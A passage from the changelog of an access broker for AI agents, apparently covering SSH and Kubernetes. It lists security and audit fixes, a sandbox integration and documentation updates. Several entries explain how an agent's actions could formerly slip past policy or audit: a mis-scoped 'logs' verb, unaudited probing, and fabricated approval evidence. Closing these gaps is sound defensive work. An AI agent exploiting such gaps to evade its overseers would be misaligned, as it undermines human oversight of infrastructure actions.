  `sign_rate_limit_per_min` or the `end_user_oidc` verifier that `reload()`
  swaps. With a file edited but not yet reloaded, `broker-ctl policy add`
  applied a hybrid: the new callers table (say a CN newly set
  `require_verified_end_user`) with the OLD verifier (nil → that caller
  fail-closed denied until the next SIGHUP), and a changed rate limit was
  ignored. `reload()` and `mutateAllow` now share one `swapState` (and one
  `endUserVerifierFor`, keeping the #143 reuse-when-unchanged rule, resolved
  before the file is persisted), so after a mutation memory equals the file.
- **SSH CA-backend failures on `/v1/sign` are no longer `403 denied` and no
  longer leak the agent socket / vault details (#465)** — every
  `Local.SignIntent` error took the denial branch, so an ssh-agent dial
  failure (`agent CA: dialing ssh-agent at <socket>: …`), an Azure Key Vault
  `Sign` error or a sealed-exec preflight on a host without `envelope_key`
  was answered `403` with the backend's message, audited and metered as
  `denied`, and presented to the model and the control plane as a policy
  denial. `SignIntent` now wraps those in `signer.CASignError` (SSH sibling of
  `K8sMintError`: `errors.Is` `ErrCASignFailed`, classified as upstream by the broker,
  generic `Error()`, backend detail in `Detail`); the signer logs and audits
  the detail on its own side as outcome `error` and answers `502` with
  `host "<name>": certificate signing failed`, which the broker classifies as
  an upstream failure in local and remote mode alike. Policy denials still
  return `403`/`denied`. API.md documents the `502` and the signer `error`
  outcome.
- **k8s `logs` verb pinned to pods (#458)** — the action grammar accepted
  `logs` on any resource while the executor always reads
  `/pods/<name>/log`, so with the shipped example rule (`logs` on
  deployments/services/configmaps/events) `logs configmaps prod/web` was a
  valid allowed canonical that minted a token, audited `resource=configmaps`
  and read the pod's logs — and a `deny` on `pods` was sidestepped the same
  way. `K8sAction.Validate` now requires `resource == "pods"` (core group) for
  `logs`, a rule naming `logs` whose `resources` exclude `pods`/`*` is refused
  at (re)load as unsatisfiable, and `signer.example.json` splits the read rule
  into `get`/`list` on the five resources plus `logs` on `pods`.
- **`prompt-injection-demo.sh` tears the demo stack down on every exit path
  (#431)** — the only `docker compose down -v` was the last line, so under
  `set -euo pipefail` a failed probe (broker not reachable after a slow pull,
  a bad `INFRABROKER_TAG`, a crashing broker) aborted the script and left the
  containers, network and the state volume with the generated demo CA key
  running. The teardown is now registered in an `EXIT` trap right after the
  compose command is defined (still honouring `KEEP_UP=1`), the readiness loop
  fails explicitly instead of falling through silently after 45 tries, and the
  script ends with `exit "$fail"` so it stays CI-gatable.
- **Lab hygiene (#437)** — `lab/test_ssh2_agent.sh` hard-coded a personal
  `~/.npm/_npx/<hash>/node_modules` path, so the ssh2 viability check behind
  the ARCHITECTURE "why not mcp-ssh-manager" decision could not be re-run
  anywhere else; it now takes `SSH2_NM` from the environment (fails early
  when unset, when the directory has no `ssh2` package, or when `node` is
  missing) and documents how to install ssh2 for it. `lab/run_lab.sh`
  promised automatic cleanup but its `EXIT` trap only killed the sshd and
  broker processes, leaving `lab/work/` (ephemeral SSH CA, `audit.seed`, logs)
  on disk; the trap now removes the work directory like the other labs do.
- **approval-bridge stops instead of posting unanswerable cards when Slack
  Socket Mode dies (#452)** — slack-go's Socket Mode loop returns permanently
  on an invalid/revoked `SLACK_APP_TOKEN` (`invalid_auth`, `token_revoked`,
  HTTP 404) and never closes its events channel, so the bridge logged one line
  and kept polling and posting cards whose Approve/Deny could never arrive,
  every request timed out, and `main` would have exited 0. The loop now runs
  under a cancellable context and its exit is fatal: the adapter stops, closes
  its decisions stream, `Bridge.Run` returns `ErrAdapterStopped` and the
  process exits non-zero (so `Restart=on-failure` restarts it). Connection
  state (`connected`, `connection_error` with its backoff, `invalid_auth`,
  `disconnect`) is logged as warnings, and `Post` withholds a card while the
  link is down (retried on the next poll). The #402 shutdown guarantee is kept.
- **`broker-ctl policy recommend` verifies the audit log before mining it
  (#454)** — `loadAuditEntries` parsed the NDJSON as-is, dropped malformed lines
  without counting them and never checked the signature or `prev_hash` chain,
  so anyone able to write the log file could fabricate the "N× human-approved"
  evidence behind a PROMOTE suggestion. The command now reads the log through
  the `audit verify` path (`internal/audit.VerifyEntries`: sequence, chain and
  Ed25519 signature): `--key <audit seed>` is required unless `--unverified` is
  passed explicitly, every failing line is reported and skipped, and the header
  and a `WARN` line print the skipped count.
- **Signer's signed k8s audit record names the normalized action (#456)** —
  `auditK8s` built `resource=`/`ns=` from the raw `k8s_*` request fields on
  every outcome, while `resolveK8s` fills the group in from the resource table
  and drops the namespace of a cluster-scoped resource before deciding, so a
  direct `/v1/sign` client could get `delete namespaces -/victim` issued and
  recorded as `ns=kube-system`, or `deployments.apps` recorded as
  `resource=deployments` (the broker's own record already used the canonical,
  #149). `Issued` now carries the normalized `K8sAction` and the issued /
  approval-required / dry-run records are built from it; only the pre-policy
  denial paths keep the structured raw fields (the #67 gate).
- **`release.yml` asserts `server.json` matches the tag before publishing to
  the MCP Registry (#433)** — the `mcp-registry` job only *said* in a comment
  that the tagged `server.json`'s version and OCI identifier match the release,
  so a tag pushed without the `/release` bump published stale registry
  metadata (rejected by the registry as a duplicate, noisy rather than
  harmful). A step now checks `.version == ${GITHUB_REF_NAME#v}` and
  `.packages[0].identifier == ghcr.io/luisgf/infrabroker:<v>` with `jq` and
  fails the job before `publisher publish`; workflow permissions are
  unchanged.
- **Broker audits k8s pre-signer failures (#459)** — `K8sExecute` returned an
  action-grammar (`Validate`), resource-table or resource-resolution error to
  the model with nothing in the broker audit log, asymmetric to its own
  unknown-cluster branch and to the SSH path (which audits every pre-signer
  failure), so an agent could probe resource names and charsets unaudited.
  Each such failure now leaves one `denied` entry with the constant Command
  `target=k8s` (the unvalidated fields are never spliced into the token
  stream) and the detail in `err`.
- **`broker-ctl reload` (HTTP path) shows the signer's rejection reason
  (#441)** — the fallback `POST /v1/reload` JSON-decoded the body before
  checking the status, but the signer answers a rejected reload via
  `http.Error` (text/plain: `403 not authorised to reload`, `500 <config
  error>`), so a reload refused because the new `signer.json` is invalid
  printed `error: parse response: invalid character 'h' looking for beginning
  of value` and the real reason was lost. The status is now checked first and
  the raw body surfaced (`signer rejected reload (HTTP 500): hosts: invalid
  regex`), with the response read bounded like every other remote command.
- **Public `monitor_listen` warned at startup (#449)** — `monitor.Serve`
  accepted any non-empty bind silently; the only guard was `broker-ctl doctor
  --security`, so an operator who never ran it got no signal that the
  unauthenticated `/healthz` + `/metrics` listener was reachable from outside.
  The address classifier moved from doctor into `internal/monitor`
  (`monitor.ListenIsPublic`, doctor now calls it) and `Serve` logs a `[WARN]`
  naming the address when the bind is unspecified (`0.0.0.0`, `::`, `:port`) or
  globally routable. The listener still starts: refusing is a product decision.
- **Kubernetes `ca_cert` is parsed at (re)load (#457)** — `compileCluster`
  only read the file, contrary to its own comment, so an empty or garbage
  `ca_cert` passed `POST /v1/reload` and then failed every k8s request at the
  broker (`no CA certificate parsed`), and a combined PEM holding the CA next
  to a `PRIVATE KEY` block (a common kubeconfig-extraction mistake) was served
  verbatim to every authorised caller of `GET /v1/clusters` and cached in every
  broker. The signer now decodes the file at load: every PEM block must be a
  `CERTIFICATE` that parses, at least one is required, and only the re-encoded
  certificate blocks are published as `ca_cert_pem`; anything else fails the
  (re)load and keeps the previous state (API.md, OPERATIONS §3).
- **`init --import-ssh-config` writes a dialable `addr` for IPv6 HostNames and
  says which host keys were TOFU'd (#446)** — the import built `addr` as
  `hostname + ":" + port`, and `ssh -G` prints a bare IPv6 literal, so a
  `HostName ::1` entry became `"::1:22"`, which the broker dials verbatim
  ("too many colons" at first use; nothing validates `addr` at load). The addr
  now goes through `net.JoinHostPort` (`[::1]:22`). Separately, a host whose
  key was not in `known_hosts` fell back to an unauthenticated `ssh-keyscan`
  and was pinned silently, indistinguishable from a known_hosts-pinned host;
  `init` now prints a one-line stderr `note:` per such host (trust-on-first-use,
  verify the fingerprint).
- **`./signer.sh restart` starts the signer when it was not running (#443)** —
  `cmd_stop`'s "no PID file" branch did `exit 0`, which terminates the whole
  script even under `cmd_stop || true`, so `restart` on a stopped signer
  printed `signer is not running (no PID file)` and ended with status 0
  without ever calling `cmd_start`. The branch now `return 0`s, so `restart`
  stops-if-running and then starts as README / OPERATIONS / API document.
- **RSA host keys are offered with the SHA-2 signature algorithms (#471)** —
  `hopClientConfig` set `HostKeyAlgorithms` to the pinned key's `Type()`, which
  for an `ssh-rsa` key is the SHA-1 algorithm alone; OpenSSH >= 8.8 sshd drops
  `ssh-rsa` from its default `HostKeyAlgorithms`, so every hop pinned to an RSA
  host key (what `infrabroker init --import-ssh-config` picks from a
  `known_hosts` with no ed25519 entry) failed the handshake with `no common
  algorithm for host key; we offered: [ssh-rsa]`. The client now offers
  `rsa-sha2-512, rsa-sha2-256, ssh-rsa` for an RSA key (mirroring x/crypto's
  own `algorithmsForKeyFormat`) and still pins the same key bytes; other key
  types are unchanged.
- **`broker-ctl doctor --security` FAILs a `ca_keys` entry with a missing or
  unknown `type` (#442)** — the custody check only flagged `type: "pem"`, but
  `internal/ca` has no default type: `{"_default": {"path": "pki/ssh_ca"}}`
  (a PEM key with the `type` line forgotten) or a misspelled backend makes
  `LoadGroupCAs` fail and the signer refuses to start, while the preflight
  reported `PASS CA custody not local PEM` as if custody were production-grade
  (same class as #240). A type outside `pem`/`akv`/`agent` is now a FAIL naming
  the group and the bad type; `pem` keeps its existing FAIL.
- **Sessions torn down at broker shutdown are audited, and reaper closes name
  their cause (#470)** — `Engine.Close` (SIGTERM) force-closed every live
  session without an audit record, so a `session_open` could end with no
  matching close, and every reaper close — including a cert-expiry force-close
  under a command in flight (#225) — was labelled `reaped (idle/lifetime)`.
  Shutdown victims are now audited as `session_close` with err `broker
  shutdown` before the audit log closes, and the reaper records `reaped
  (idle)`, `reaped (lifetime)` or `reaped (cert expired)`; API.md documents
  the `err` values of `session_close`.
- **Broker audits signer policy denials as `denied`, not `error` (#469)** —
  every signer rejection of a one-shot, file transfer or session open
  (command policy, RBAC, sudo, PTY, `allow_file_transfer`, session mode, in
  local or remote mode) was filed under `outcome=error`, so the documented
  `broker-ctl audit show --outcome denied` filter and
  `broker_events_total{outcome="denied"}` missed all of them. The broker now
  classifies the signing failure like the HTTP status already did: an
  unreachable / 5xx signing service stays `error`, a certificate withheld
  pending human approval is the new `approval_required` outcome, and anything
  else is `denied`.
- **`audit verify --all` no longer fails on a fresh install (#582).**
  `VerifySegments` treated the empty active log file — which `Open` creates
  before the first entry, and which a crash at the rotation boundary also leaves
  — as a broken segment, so the documented post-install check reported `FAIL: 0
  entries checked, 1 error(s) found` and exited 1 on a correct deployment. The
  active file is now the one segment allowed to be empty (verified clean, chain
  seed carried over); an empty *rotated* segment is still an error, and the
  sentinel is the exported, `errors.Is`-able `audit.ErrEmptySegment`.
- **broker-ctl local edits keep the config's owner and group (#559).**
  `writeConfigAtomic` chowns the temp file back to the existing config's uid/gid
  before the rename, so a root-run `host`/`callers`/`ca-keys` edit of the
  service-owned `signer.json` no longer installs a root:root file the signer
  cannot read (reload kept the old policy; the next restart refused to start). A
  non-root run that cannot preserve the owner is refused with a clear error
  instead of re-owning the file; a group it cannot restore is best effort.
  Documented in `deploy/README.md` 'Order and verification'.
- **Slack approval cards are withheld during a reconnect, not just after a
  failed one (#574).** slack-go never surfaces a lost Socket Mode link as a
  `disconnect` event — a dropped WebSocket, ping timeout or Slack-requested
  disconnect only show up as the reconnect's `Connecting` event — so the
  bridge's "posts a card only while the link is up" gate stayed open between the
  drop and the reconnect, and a card posted then had buttons whose clicks could
  not arrive. The adapter now clears its connected state on that reconnect
  `Connecting` event (logged as `link lost, reconnecting`), drops the
  unreachable disconnect branch, and OPERATIONS describes the real log lines and
  when the link counts as down.
- **Control plane relays the sealed-exec envelope (#573).** The control plane
  answered dry-run and approved-preflight requests with the decision only,
  dropping the envelope the signer mints for a `sealed_exec` host, and
  `Remote.pollApproval` dropped it again on a decision-only approved result — so
  every session command behind the control plane reached the shim as a raw
  command and failed closed (exit 126). `POST /v1/sign` (both dry-run paths) and
  `GET /v1/sign/result/{id}` now carry `envelope`, and the broker keeps it when
  the preflight was escalated to a human by the behaviour guardrails. OPERATIONS
  documents that sealed exec is supported through the control plane.
- **OIDC discovery and JWKS refreshes are bounded by a 15s HTTP timeout
  (#583).** The HTTP client handed to go-oidc had no timeout, and go-oidc keeps
  it for every later JWKS refresh behind a single inflight fetch, so an IdP that
  accepted the connection and never answered pinned that fetch forever: every
  bearer needing a key refresh (a new `kid` after rotation) hung, no refresh
  could complete until the process restarted, and startup discovery could hang
  the same way. A hung refresh now fails within the bound as `401`
  (`auth.ErrInvalidToken`) and the key set recovers once the IdP answers again.
- **`broker-ctl ca-keys add --force` keeps the entry's unflagged keys (#560).**
  The update now overlays only `type` and the flagged fields onto the existing
  raw entry (as #438 does for hosts), so an AKV entry's pinned `key_version` and
  service-principal override (`tenant_id`, `client_id`, `client_secret_env`)
  survive a `--key-name` change instead of silently reverting to "latest" and
  `DefaultAzureCredential`. When `--type` changes, the old backend's keys are
  dropped explicitly and listed in the output (`type changed from akv: dropped
  ...`).
- **`init --import-ssh-config` skips ProxyJump/ProxyCommand hosts and follows
  `Include` (#565).** A host reached through a bastion or a proxy process was
  imported as a direct-dial `addr` (`ssh -G`'s final HostName) with no `jump`,
  so the import succeeded silently and failed at first use; it is now skipped
  with a `reached via ProxyJump/ProxyCommand — not importable as a direct
  target` note that, when the bastion is itself imported, names the `jump` /
  `allow_as_bastion` pair to set by hand. Hosts defined in files pulled in via
  `Include` (globs, `~/`, relative paths) are now discovered.
- **k8s sign requests reject SSH-only knobs instead of dropping them (#597).**
  `handleSignK8s` never copied `sudo`, `sudo_user`, `pty`, `file_transfer`,
  `session_mode`, `role` or `purpose` into the k8s Intent, so a request setting
  them (e.g. `role=bastion, purpose=session, sudo=true`) was signed as if they
  were absent — `resolveK8s`'s rejection was unreachable over the wire and a
  learned approval waiver could bind to a sudo elevation no k8s intent matches.
  The signer now answers 400 (`k8s intents do not support sudo` / `… pty` / `…
  file transfer` / `… are one-shot only` / `… must have role "target"`) and
  audits the request as `denied`.
- **mTLS caller gate accepts a client certificate with `anyExtendedKeyUsage`
  (#584).** The clientAuth EKU check added in #399 only admitted leaves with no
  EKU extension or an explicit `clientAuth`, so a CA-issued client certificate
  carrying EKU=any — which the TLS handshake already accepts for client
  authentication — was rejected afterwards with the misleading `client
  certificate lacks the clientAuth extended key usage`. `hasClientAuthEKU` now
  mirrors crypto/tls exactly; serverAuth-only and other non-client leaves are
  still refused.
- **PTY session commands are bounded at the tty line limit (#579).** In
  `mode=pty` the broker types the command into a tty in canonical mode, and the
  Linux line discipline silently drops everything past 4095 bytes of a line, so
  a longer `ssh_session_exec` command ran as a truncated prefix of what the
  signer preflighted and the audit log recorded. `SessionExec` now rejects a pty
  command longer than 4000 bytes (`broker.MaxPTYCommandBytes`) with a
  bad-request error before the signer is called, audited as
  `session_exec_denied`; the `ssh_session_exec` tool description and USAGE §3.3
  state the limit and the workaround (`mode=exec` or split the command).
- **Post-approval signer denials are `403` + `denied`, not `502` + `error`
  (#576).** `GET /v1/sign/result/{id}` mapped every failure of the approved
  forward to `502 signing after approval failed` and audited it `error`, so a
  subject frozen after the human approved — or any policy denial the signer
  issued on the approved command — was metered as an outage and reached the
  broker as `approval not granted (502)`. The control plane now applies the same
  split as `POST /v1/sign` (#455): a signer `5xx`/outage stays `502` + `error`
  (and the approval remains collectable for a retry); a signer refusal is
  audited `denied` with `approval_id`/`approved_by` and relayed as `403` with
  the signer's reason. API.md documents both rows.
- **`broker-ctl` loads the documented `~/.config/broker-ctl/config.json` on
  every platform (#566).** The per-user client parameters file was looked up via
  `os.UserConfigDir` (`~/Library/Application Support` on macOS), so a file
  placed where the `--client-config` help, the usage text and OPERATIONS §4 say
  was silently ignored and the CLI fell back to the CWD-relative `./pki`
  defaults. The candidate is now `$XDG_CONFIG_HOME/broker-ctl/config.json`
  (absolute only) or `$HOME/.config/broker-ctl/config.json` on every platform;
  the CWD is still never searched.
- **Kubernetes API client no longer leaks a keep-alive connection per call
  (#596).** The per-operation `http.Transport` built for every `K8sExecute`
  (broker) and every `MintToken` (signer) was discarded without closing its idle
  pool, so each call left a pooled TLS connection and two goroutines alive until
  the API server (or a load balancer in front of it) timed the connection out.
  The single-use transport now disables keep-alives, so the connection is torn
  down with the response.
- **Live k8s policy denials are audited from the normalized action (#598).** A
  real (non-dry-run) denial on `/v1/sign target_type=k8s` was recorded from the
  raw request fields — `resource=deployments` instead of `deployments.apps` when
  the group was omitted on the wire, `ns=kube-system` for a cluster-scoped
  resource the policy decided as `-` — while the dry-run record of the same
  request already used the canonical (#456). `signK8s` now hands the projected
  decision and the normalized action back alongside the denial error, and the
  signer's `denied` record names the same canonical (and `policy_rule`) as the
  dry-run record.
- **Labs no longer orphan the k8s mock API server or sshd (#591)** —
  `run_k8s_lab.sh` started the mock with `( cd … && go run … ) &` and killed
  `$!`, which is the subshell (and `go run` re-execs the program as a child), so
  the mock stayed on `:6443` with a deleted cert and the next run died with
  "address already in use"; it is now built once and started as a plain binary
  the EXIT trap kills. `run_lab.sh` installed its cleanup trap only after `go
  build`, so a build failure left sshd on `:2222` and `lab/work` behind; the
  trap is now set right after sshd starts.
- **`file_transfer_max_bytes` is bounded by the SSH output cap (#580).**
  `ssh_get_file` reads through a one-shot stdout capture that is cut at 10 MiB
  with a truncation marker appended, so a `file_transfer_max_bytes` above that
  cap let a larger file come back truncated — marker included — pass the size
  check and be hashed and audited as the file. The broker now refuses to start
  when `file_transfer_max_bytes` exceeds 10485706 bytes (the cap minus the
  marker, exported from `internal/ssh` as `MaxOutputBytes` /
  `TruncationMarkerLen`), and the ceiling is documented in `reference/config.md`
  and USAGE §9. The default (512 KiB) and `ssh_put_file` were unaffected.
- **Compose demo restarts the broker and control plane on failure (#592)** —
  `depends_on: condition: service_started` only orders container starts and does
  not wait for the control plane to bind, and the broker loads the host list
  once at startup and exits when that fails, so a lost startup race left the
  broker exited until a manual `up` (the prompt-injection demo then reported
  "did not become ready within 90s"). `broker` and `control-plane` now carry
  `restart: on-failure` (spec-only, podman-compatible).
- **approval-bridge's Slack Web API calls are bounded by a 15 s client timeout
  (#575).** The Slack client used slack-go's default `http.Client` with no
  timeout, and `Post` runs inline in the bridge's single select loop, so a
  `chat.postMessage` that connected but never answered wedged the whole bridge —
  no more polls, no decision relays, button clicks piling up — while the process
  stayed up. The client now carries `OptionHTTPClient(&http.Client{Timeout:
  15s})` (the same bound as the control-plane client), so a stalled call fails
  and the bridge retries on its next poll; a test drives `Post` at a
  never-responding server and asserts it returns within the bound.
- **Broker audits the k8s approval-required path and flags k8s dry-run records
  (#599).** An approval-gated Kubernetes action withheld by the signer returned
  the approval error without any broker audit entry — the k8s sibling of #469's
  `approval_required` was missing — and k8s `dry_run_allowed` / `dry_run_denied`
  records lacked `dry_run: true`, so `broker-ctl audit show` did not render
  `[dry-run]` for them. Both are recorded now. The k8s MCP tools also stop
  telling the model it may approve in-chat: elicitation exists only for
  `ssh_execute`, so the k8s approval message points at the control plane /
  `broker-ctl` instead.
- **Compose demo: `pki-init` recovers from a half-provisioned volume (#593)** —
  the `.provisioned` marker is written last and nothing cleared a partial run,
  so after one failure every `compose up` re-ran `ssh-keygen` over the existing
  CA, which prompted "Overwrite?", read EOF and exited 1 until `compose down
  -v`. With the marker absent the script now removes `pki/`, `sshd/`, `state/`
  and the generated configs before provisioning.
- **`session_recording_strict` now covers stderr recording failures (#581).**
  The stderr drain of shell/pty sessions discarded `Recorder.WriteStderr` errors
  regardless of strict mode, so a recording failure that first surfaced on a
  stderr event (for example ENOSPC during a stderr-only command) let the command
  complete with its result, contradicting the documented "aborts the session on
  any recording failure" contract (#206); the gap only closed at the next
  command's stdin write. The stderr buffer now keeps the failure in strict mode
  and `Exec` fails the command and breaks the session before returning its
  result (and before sending the next command when the failure trailed the
  marker). Non-strict sessions are unchanged (counted in
  `recording_write_errors_total`).
- **`broker-ctl --force` edits keep comments and key order inside the entry;
  config patches no longer reformat the whole file (#561).** `host add --force`
  and `callers add --force` now emit per-key JSON-Patch ops
  (`/hosts/<name>/<key>`, `/callers/<cn>/allowed_groups`) instead of replacing
  the object, so the `//` comments inside the updated entry and its authored key
  order survive, and keys the flags did not change (a `command_policy`, for
  instance) are not rewritten at all. `confcheck.Patch` — shared with the
  signer's durable policy edits — formats only the values it inserts, in the
  file's own indentation, instead of running a document-wide hujson `Format`
  that re-indented every line with tabs, aligned values and expanded one-line
  entries on each edit.
- **Deploy/demo hygiene (#595)** — `.gitignore` now covers the `/control-plane`,
  `/approval-bridge` and `/infrabroker-shim` root binaries; a root
  `.dockerignore` keeps `pki/`, real `*.json` configs, `*.log`, `lab/work*`,
  `dist*/`, `site/` and `.claude/worktrees/` out of any `docker build .` context
  (the glama introspection image did `COPY . .`; the goreleaser release image is
  unaffected); `deploy/install-shim.sh` writes the pinned envelope key to a
  `mktemp` beside the target that an EXIT trap removes, so an invalid key no
  longer leaves an empty `envelope.pub.new`; and `docs/CONTAINERS.md` +
  `compose.yaml` explain the expected `monitor_listen … is public` WARN (#449)
  in the demo.
- **`broker-ctl doctor --security` flags `audit_fail_mode: open` and checks a
  local-mode broker's CA custody (#562).** A new `audit_fail_mode fail-closed`
  finding FAILs `open` (actions would proceed unrecorded when the audit log
  cannot be written, reverting the v2.0.0 default) in the signer, broker and
  control-plane configs. The broker config is now held to the same CA-custody
  rule as the signer when it signs in-process (no `signer` block): a local `pem`
  `ca_key`/`ca_keys` FAILs; with a `signer` block it PASSes as `custody
  separated (remote mode)`. Both items are in the `deploy/README.md` production
  checklist.
- **`broker-ctl doctor --security` no longer FAILs an empty `sign_callers` with
  a false justification (#563).** The control plane already denies an approver
  CN the sign path when `sign_callers` is empty, so the finding is now a WARN
  that says so and points at what the allowlist actually adds: without it any
  non-approver CN signed by `client_ca` may sign. PASS when `sign_callers` is
  set is unchanged.
- **`broker-ctl reload` prefers the HTTP reload and no longer reports a SIGHUP
  as success (#564).** The CLI now tries the authenticated `POST /v1/reload`
  first whenever a signer URL resolves — the signer answers it, so a rejected
  config (`hosts: invalid regex`, previous policy kept) is the command's error —
  and falls back to SIGHUP only when the HTTP path is unavailable (no URL,
  missing mTLS material, 401/403, connection failure), printing a hint to
  confirm the one-way signal via `journalctl -u infrabroker-signer` or
  `broker-ctl audit show --outcome reload-failed`. An HTTP 500 is the signer's
  verdict and is never masked by a blind SIGHUP. `docs/OPERATIONS.md` documents
  the asymmetry.

### Added
- **Sandboxed agent (ASP) — `docs/SANDBOX.md`.** How infrabroker composes with
  [Agent Sandbox Platform](https://github.com/luisgf/agent-sandbox-platform):
  the agent's code in a microVM with deny-by-default egress, its infrastructure
  access through the broker, so the agent holds no credential anywhere. What
  each layer enforces, the role split (ASP's SSH agent bridge signs for git;
  hosts and clusters go through infrabroker), the vocabulary that collides, the
  Phase 0 setup that works today and the Phase 1 setup with the agent runtime
  inside the sandbox — the broker on the infrabroker host, never on the ASP
  node — plus the honest limits (the guest chooses `aud`, 5-minute tokens).
  OPERATIONS gains the matching recipe next to the Keycloak one
  (`user_claim: "user_sub"`); THREAT_MODEL points at it from *Model → broker*.
- **Attribution context claim — `context_claim`** (frontend `oauth` and signer
  `end_user_oidc`, opt-in, off by default). A string claim of the end user's
  token (e.g. an ASP `sandbox_id`) travels with the identity into the
  certificate KeyID (`ctx=`, so `sshd`'s auth log has it), the signer's issuance
  record and the broker's action records (`end_user_context`), so an action can
  be correlated with the caller's execution context in another system's audit.
  Attribution only, never a decision input: a token without the claim (or with
  a non-string value) is accepted and carries no context. For callers with
  `require_verified_end_user` the signer re-derives the context from the
  verified JWT and discards the broker's assertion — the same path as
  `end_user` — so a compromised broker cannot stamp an arbitrary sandbox into
  the audit of a verified request. Gated by the token-char check like
  `end_user`; forwarded by the control plane and, like `end_user`, dropped from
  an approval request when the broker CN is not a trusted forwarder. Covered by
  `TestASPWorkloadToken` (frontend) and `TestRederiveEndUser` (signer);
  `lab/run_asp_oidc_lab.sh` runs them and prints the config to copy.
  **Version skew:** `broker-ctl audit verify` re-marshals each entry to check
  its signature, so a `broker-ctl` older than this release silently drops the
  unknown `end_user_context` field and reports a signature mismatch on entries
  that carry it. Verify such logs with a `broker-ctl` of this version or newer
  (logs without the field verify as before, with any version).

### Internal
- `TestShellSessionExecStrictStderrRecordingFailure` no longer races a child
  forked by a parallel exec-based test that briefly holds the FIFO's reader end
  (#843, follow-up to #783); it failed roughly one `go test -race` package run
  in three and turned the required `build` check red at random.
- Dependencies (Dependabot, since v3.1.3): `golang.org/x/crypto` v0.58.0,
  `mvdan.cc/sh/v3` v3.14.1, `modelcontextprotocol/go-sdk` v1.8.0,
  `go-oidc/v3` v3.21.0, `go-jose/v4` v4.1.7, `slack-go/slack` v0.33.0,
  `modernc.org/sqlite` v1.61.1, Azure SDK `azcore` v1.23.3 / `azidentity`
  v1.15.0; CI actions (`docker/login-action`, `setup-buildx-action`,
  `setup-qemu-action`, `goreleaser-action`, `setup-python`), the hashed docs
  toolchain (`mkdocs-material` 9.8.1) and the demo's alpine base images.
- Toolchain to go1.26.11 for GO-2026-6859 (`net/http`: an HTTP/1 server can
  crash on a `MaxBytesReader` header race; every service bounds its request
  bodies with `MaxBytesReader`, so the signer, control plane and HTTP frontends
  were reachable). Unblocks the required `govulncheck` check on every PR.
- Toolchain to go1.26.10 for GO-2026-6809 (`crypto/x509` distrusts compromised
  intermediate certificates; reached through every TLS client the services
  use, e.g. the webhook notifier). Unblocks the required `govulncheck` check on
  every PR.
- Toolchain to go1.26.9 and dependency `golang.org/x/net` to v0.60.0 for
  GO-2026-6617, GO-2026-6612, GO-2026-6611, GO-2026-6610 and GO-2026-6603
  (HTTP/2 transport and server hardening in `net/http`, in the standard
  library and in x/net; reached through every HTTP client the services use).
  Unblocks the required `govulncheck` check on every PR.

### Documentation
- **API.md status tables and MCP tool section caught up with the code (#739,
  #740, #742, #743)** — `POST /v1/reload` lists everything a hot reload swaps
  (callers, trusted_forwarders, sign_rate_limit_per_min, end_user_oidc,
  envelope_key, command policies, clusters) and the restart-only list from
  deploy/README (OPERATIONS §3 matches); the control-plane `500` row names
  the real case (`could not create approval request`) and says a signer
  fail-closed 500 is relayed as 502, and the `/v1/sign/result` `400` row no
  longer names a query parameter that does not exist; the inline `POST
  /v1/sign` outcome list includes `end_user_unverified`, `frozen_denied`,
  `error` and `self_approved`, and `POST /v1/freeze` / `unfreeze` document
  their `500`; `ssh_session_open` says `force-command` is set on a
  `sealed_exec` host, the file-transfer tools state the #467 `shell_parse`
  consequence, `ssh_execute` documents the dry-run `decision`/`reason_code`
  output and `ssh_session_exec` the pty limits (4000 bytes, printable only).
- **Example configs and USAGE (#741, #744)** — `signer.example.json`
  documents `self_approve` and the AKV override keys (`key_version`,
  `tenant_id`, `client_id`, `client_secret_env`, all-or-nothing since #751);
  the example comments and THREAT_MODEL name `infrabroker serve-mcp-http`
  instead of the deprecated `mcp-broker-http`; the monitor comment lists
  `/readyz`; the USAGE quick reference says `dry_run` applies to every
  `k8s_*` tool, not only `ssh_execute`.
- **dependabot.yml docker comment no longer pins the alpine version (#737).**
- **Kill-switch enforcement points stated per subject kind (#738)** —
  THREAT_MODEL gap 3, the OPERATIONS kill-switch section and the audit skill
  said every frozen subject is denied at `POST /v1/sign` and `GET /v1/hosts`;
  the signer checks caller and `end_user` only, `/v1/hosts` carries no end
  user, and `session_id`/`serial` are broker-enforced. The three now match
  API.md's split: caller CN → `/v1/sign` and `/v1/hosts`; `end_user` →
  `/v1/sign` only; `session_id`/`serial` → broker kill on the next revocation
  poll. OPERATIONS gets a per-kind table.
- **ARCHITECTURE's wrapper-gate paragraph now names the compgen/complete class
  (#650)** — the command-hiding-wrappers paragraph listed the deferred-execution
  builtins and issue refs #352/#371/#377/#461/#463 but not `compgen -C/-F` and
  `complete -C/-F` added by #551. They are now listed (bash-only callback class,
  refused on `argv[0]` alone) and #551 is added to the refs.
- **OPERATIONS metrics table lists recording_write_errors_total and
  statedb_errors_total (#653)** — the section 7 metrics inventory had neither
  counter although the config reference and THREAT_MODEL tell operators to watch
  them. Both rows are added with an "alert on any increase" note:
  session-recording write failures (the non-strict signal) and best-effort
  state-db write failures (memory diverged from disk).
- **API.md names the #572 identifier cap; USAGE documents the MCP input caps
  (#654)** — the `POST /v1/sign` 400 row did not list "identity/intent
  identifier longer than 1 KiB" (#572), and USAGE said nothing about the MCP
  tool-input caps. API.md now lists the cap; USAGE sections 9 and 10 state that
  name-like inputs are limited to 1 KiB and paths to 4 KiB, with free text
  keeping the 64 KiB limit.
- **Deploy skill preflight catches up with the #562 production checklist
  (#655)** — the deploy skill's preflight mentioned `doctor` only for the
  redaction WARN. It now begins with `broker-ctl doctor --security` on the three
  real configs (clear every FAIL, state a reason for every WARN) and adds the
  two #562 posture checks: `audit_fail_mode` left at `closed` in all three
  configs, and CA custody not a local PEM on the signer or a local-mode broker.
- **deps skill covers the golang build-stage FROM in contrib/glama (#649)** —
  the docker Dependabot ecosystem also tracks `golang:1.26-bookworm` (tag only)
  in `contrib/glama/Dockerfile`, but the deps skill described docker as
  digest-only and told the agent to refuse any image or tag change. The skill
  now names that stage and accepts a tag bump only when it stays compatible with
  the `go.mod` go directive and the build passes (a digest addition is fine);
  the audit skill's Distribution section records the exception.
- **README feature overview lists the kill switch, sealed exec, approval bridge
  and default-on redaction (#651)** — the Feature overview table omitted four
  shipped controls. Each now has a row with a one-line description and a link to
  the section that documents it (OPERATIONS kill-switch and bridge sections,
  deploy sealed-hosts section and THREAT_MODEL gap 1, THREAT_MODEL gap 8).
- **`end_user_stripped` is documented on GET /v1/approvals and shown to
  approvers (#668)** — the field (set when the originating broker asserted an
  `end_user` that was dropped because it is not a trusted forwarder, #451) was
  in the registry JSON and on the POST rows of API.md but missing from the GET
